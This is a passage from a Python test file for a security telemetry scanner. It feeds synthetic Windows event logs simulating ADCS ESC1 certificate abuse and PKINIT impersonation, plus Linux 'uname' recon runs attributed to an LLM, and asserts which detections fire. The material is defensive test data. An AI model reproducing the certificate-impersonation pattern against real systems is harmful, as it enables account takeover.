                        '<Data Name="CertIssuerName">Corp-Root-CA</Data>'
                        '<Data Name="CertSerialNumber">2A0000000C01842F3E7F6C3D4E00000000000C</Data></EventData>'
                    ),
                },
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    res_sent = scan_telemetry_file(sent_tp)
    reasons_sent = {r for c in res_sent for r in c.reasons}
    assert "adcs_esc1_san_mismatch" in reasons_sent
    assert "adcs_pkinit_cert_impersonation" in reasons_sent

    # 2. Elastic ECS winlog.event_data parity
    ecs_tp = tmp_path / "elastic_adcs_tp.jsonl"
    ecs_tp.write_text(
        "\n".join(
            json.dumps(r)
            for r in [
                {
                    "@timestamp": "2026-12-06T21:02:31Z",
                    "host": {"name": "ca01"},
                    "winlog": {
                        "event_id": "4887",
                        "computer_name": "ca01.corp.example.test",
                        "event_data": {
                            "Requester": "CORP\\svc_app",
                            "CertificateTemplate": "CorpVPNUser",
                            "SerialNumber": "abcdef0123456789",
                            "SubjectAlternativeName": "Other Name:\n Principal Name=adm.alice@corp.example.test",
                        },
                    },
                },
                {
                    "@timestamp": "2026-12-06T21:02:35Z",
                    "host": {"name": "dc01"},
                    "winlog": {
                        "event_id": "4768",
                        "computer_name": "dc01.corp.example.test",
                        "event_data": {
                            "TargetUserName": "adm.alice",
                            "CertIssuerName": "Corp-Root-CA",
                            "CertSerialNumber": "ABCDEF0123456789",
                        },
                    },
                },
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    res_ecs = scan_telemetry_file(ecs_tp)
    reasons_ecs = {r for c in res_ecs for r in c.reasons}
    assert "adcs_esc1_san_mismatch" in reasons_ecs
    assert "adcs_pkinit_cert_impersonation" in reasons_ecs

    # 3. Benign negative control: self-enrollment (alice -> alice) + machine account PKINIT (WS02$) -> 0 alerts
    benign = tmp_path / "adcs_benign.jsonl"
    benign.write_text(
        "\n".join(
            json.dumps(r)
            for r in [
                {
                    "@timestamp": "2026-12-06T10:00:00Z",
                    "winlog": {
                        "event_id": "4887",
                        "computer_name": "ca01.corp.example.test",
                        "event_data": {
                            "Requester": "CORP\\alice",
                            "SerialNumber": "111122223333",
                            "SubjectAlternativeName": "Other Name: Principal Name=alice@corp.example.test",
                        },
                    },
                },
                {
                    "@timestamp": "2026-12-06T10:00:05Z",
                    "winlog": {
                        "event_id": "4768",
                        "computer_name": "dc01.corp.example.test",
                        "event_data": {
                            "TargetUserName": "WS02$",
                            "CertIssuerName": "Corp-Root-CA",
                            "CertSerialNumber": "999988887777",
                        },
                    },
                },
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(benign) == []


def test_linux_waagent_uname_arch_flags_no_redundant_recon_fp(tmp_path: Path) -> None:
    """Linux cloud-agent `uname -m`/`-p`/`-r` checks do not trigger multi_worker_redundant_recon; `uname -a` still catches LLM recon."""
    import json

    benign_uname = tmp_path / "waagent_uname_tn.jsonl"
    benign_uname.write_text(
        "\n".join(
            json.dumps(
                {
                    "timestamp": f"2026-12-06T08:00:{i:02d}Z",
                    "source_host": "lnx01",
                    "actor": "root",
                    "event_type": "process_exec",
                    "surface": "endpoint",
                    "parent_process": "bash",
                    "process": "uname",
                    "command_line": cmd,
                    "action": "process_create",
                }
            )
            for i, cmd in enumerate(["uname -m", "uname -p", "uname -m", "uname -p", "uname -r", "uname -svm"], start=1)
        )
        + "\n",
        encoding="utf-8",
    )
    res_tn = scan_telemetry_file(benign_uname)
    assert not any("multi_worker_redundant_recon" in c.reasons for c in res_tn)

    tp_uname_a = tmp_path / "llm_uname_a_tp.jsonl"
    tp_uname_a.write_text(
        "\n".join(
            json.dumps(
                {
                    "timestamp": f"2026-12-06T08:00:{i:02d}Z",
                    "source_host": "lnx01",
                    "actor": "www-data",
                    "event_type": "process_exec",
                    "surface": "endpoint",
                    "parent_process": "bash",
                    "process": "uname",
                    "command_line": "uname -a",
                    "action": "process_create",
                }
            )
            for i in (1, 4, 8)
        )
        + "\n",
        encoding="utf-8",
    )
    res_tp = scan_telemetry_file(tp_uname_a)
    assert any("multi_worker_redundant_recon" in c.reasons for c in res_tp)


